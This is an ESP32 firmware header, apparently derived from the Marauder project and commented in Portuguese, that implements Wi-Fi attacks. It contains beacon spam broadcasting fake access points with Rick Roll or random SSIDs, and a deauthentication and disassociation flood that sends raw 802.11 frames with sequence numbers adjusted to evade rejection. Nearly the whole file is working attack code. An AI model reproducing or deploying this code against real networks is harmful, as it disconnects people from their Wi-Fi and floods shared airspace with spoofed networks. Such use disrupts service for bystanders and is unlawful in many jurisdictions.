#pragma once
#include "config.h"

#if FEATURE_WIFI
#include <WiFi.h>
#include <esp_wifi.h>

// ══════════════════════════════════════════════════════════
//  overflow_attack_wifi.h — Base 1:1 Marauder
// ══════════════════════════════════════════════════════════

enum AttackType {
  ATTACK_NONE = 0,
  ATTACK_BEACON_RICKROLL,
  ATTACK_BEACON_RANDOM,
  ATTACK_DEAUTH_FLOOD
};

static AttackType currentAttack = ATTACK_NONE;
static unsigned long lastAttackTime = 0;
static int attackCount = 0;

// Base de Redes (Lista fixa para o celular não rejeitar)
struct FakeAP {
  char ssid[33];
  uint8_t mac[6];
  uint8_t channel;
};

#define MAX_FAKE_APS 50
static FakeAP fakeAPs[MAX_FAKE_APS];
static int fakeAPCount = 0;

const char* rickRollSSIDs[] = {
  "01 Never gonna give you up",
  "02 Never gonna let you down",
  "03 Never gonna run around",
  "04 and desert you",
  "05 Never gonna make you cry",
  "06 Never gonna say goodbye",
  "07 Never gonna tell a lie",
  "08 and hurt you"
};
const int rickRollCount = 8;

// Template do Beacon Frame 802.11 (Marauder Base)
static uint8_t beacon_template[128] = { 
  0x80, 0x00, 0x00, 0x00, //Frame Control, Duration
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff, //Destination address 
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06, //Source address - overwritten later
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06, //BSSID - overwritten to the same as the source address
  0xc0, 0x6c, //Seq-ctl
  0x83, 0x51, 0xf7, 0x8f, 0x0f, 0x00, 0x00, 0x00, //timestamp
  0x64, 0x00, //Beacon interval
  0x31, 0x00, //Capability info
  0x00        //SSID tag
};

static uint8_t post_base[39] = {
  0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c, // Supported Rates
  0x03, 0x01, 0x04, // DS Parameter (Channel)
  0x30, 0x18, 0x01, 0x00, 0x00, 0x0f, 0xac, 
  0x02, 0x02, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x00, 0x0f, 0xac, 
  0x04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x02, 0x00, 0x00
};

// Template do Deauth Frame 802.11 (Marauder Base)
static uint8_t deauth_template[26] = {
  0xc0, 0x00, 0x3a, 0x01,
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0xf0, 0xff, 0x02, 0x00
};

static void emptySnifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  // Callback vazio (Evita Watchdog Panic no ESP-IDF)
}

static uint8_t currentAttackChannel = 0;

static void setAttackChannel(uint8_t channel) {
  if (channel == currentAttackChannel) return; // Evita resetar o driver do WiFi a toa
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous_rx_cb(&emptySnifferCallback);
  esp_wifi_set_promiscuous(true);
  currentAttackChannel = channel;
}

// ==========================================
//  SETUP DAS LISTAS DE ATAQUE
// ==========================================
static void generateRandomSSID(char* ssid) {
  const char charset[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
  int len = random(6, 12);
  for (int i = 0; i < len; i++) {
    ssid[i] = charset[random(sizeof(charset) - 1)];
  }
  ssid[len] = '\0';
}

static void buildFakeAPs(AttackType type) {
  fakeAPCount = 0;
  
  if (type == ATTACK_BEACON_RICKROLL) {
    for (int i = 0; i < rickRollCount; i++) {
      strncpy(fakeAPs[i].ssid, rickRollSSIDs[i], 32);
      fakeAPs[i].channel = 1; // Transmitir no canal 1 por padrão
      fakeAPs[i].mac[0] = 0x32; // MAC Local
      for (int j = 1; j < 6; j++) fakeAPs[i].mac[j] = random(256);
      fakeAPCount++;
    }
  } 
  else if (type == ATTACK_BEACON_RANDOM) {
    int maxSpam = 30; // 30 Redes simultâneas para estourar o celular
    int mainChannels[] = {1, 6, 11}; // Os canais mais escutados pelos celulares
    
    for (int i = 0; i < maxSpam; i++) {
      generateRandomSSID(fakeAPs[i].ssid);
      fakeAPs[i].channel = mainChannels[(i / 10) % 3]; // Agrupa 10 por canal para evitar Channel Hopping Lag
      fakeAPs[i].mac[0] = 0x32;
      for (int j = 1; j < 6; j++) fakeAPs[i].mac[j] = random(256);
      fakeAPCount++;
    }
  }
}

// ==========================================
//  NÚCLEO DO ATAQUE
// ==========================================
static void attackInit() {
  WiFi.mode(WIFI_OFF);
  delay(100);

  wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
  esp_wifi_init(&cfg);
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();

  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&emptySnifferCallback);
  
  currentAttackChannel = 0; // RESET CRÍTICO DO ESTADO DO CANAL
}

static void attackStop() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  esp_wifi_stop();
  currentAttack = ATTACK_NONE;
  WiFi.mode(WIFI_STA); 
}

static void sendBeacon(FakeAP ap) {
  int ssidLen = strlen(ap.ssid);
  if (ssidLen > 32) ssidLen = 32;

  // Usa o MAC estático pre-gerado! (Isso corrige o bug de não aparecer na lista)
  memcpy(&beacon_template[10], ap.mac, 6);
  memcpy(&beacon_template[16], ap.mac, 6);
  
  beacon_template[37] = ssidLen; 
  memcpy(&beacon_template[38], ap.ssid, ssidLen); 

  post_base[12] = ap.channel; 
  memcpy(&beacon_template[38 + ssidLen], post_base, 39);
  
  int frameSize = 38 + ssidLen + 39;

  setAttackChannel(ap.channel);
  esp_wifi_80211_tx(WIFI_IF_STA, beacon_template, frameSize, false);
}

static void sendDeauth(uint8_t* apMac, uint8_t channel, uint8_t reasonCode) {
  // Destino (Broadcast)
  uint8_t broadcastMac[] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(&deauth_template[4], broadcastMac, 6);
  
  // Fonte e BSSID (O Roteador Alvo)
  memcpy(&deauth_template[10], apMac, 6);
  memcpy(&deauth_template[16], apMac, 6);
  
  // Reason code (Normalmente 2 ou 7)
  deauth_template[24] = reasonCode;
  
  setAttackChannel(channel);
  
  // Dispara pacotes sequenciais rapidamente (Rajada)
  for (int i = 0; i < 5; i++) {
    // Envia pacote de Desautenticação (Deauth = 0xC0)
    deauth_template[0] = 0xC0;
    esp_wifi_80211_tx(WIFI_IF_STA, deauth_template, sizeof(deauth_template), false);
    
    // Envia pacote de Desassociação (Disassoc = 0xA0) para cobrir mais aparelhos
    deauth_template[0] = 0xA0;
    esp_wifi_80211_tx(WIFI_IF_STA, deauth_template, sizeof(deauth_template), false);
    
    // Incrementa a Sequence Control (Segredo do Marauder para Deauth não ser ignorado)
    uint16_t seq = (deauth_template[22] | (deauth_template[23] << 8));
    seq = (seq + 0x10) & 0xFFF0;
    deauth_template[22] = seq & 0xFF;
    deauth_template[23] = (seq >> 8) & 0xFF;
  }
}

// ==========================================
//  CONTROLE EXTERNO (Chamado pelo .ino)
// ==========================================
static void startWiFiAttack(AttackType type) {
  if (currentAttack != ATTACK_NONE) {
    attackStop();
  }
  
  currentAttack = type;
  attackCount = 0;
  lastAttackTime = millis();
  
  if (type != ATTACK_NONE) {
    attackInit();
    if (type == ATTACK_BEACON_RICKROLL || type == ATTACK_BEACON_RANDOM) {
      buildFakeAPs(type);
    }
  }
}

#endif
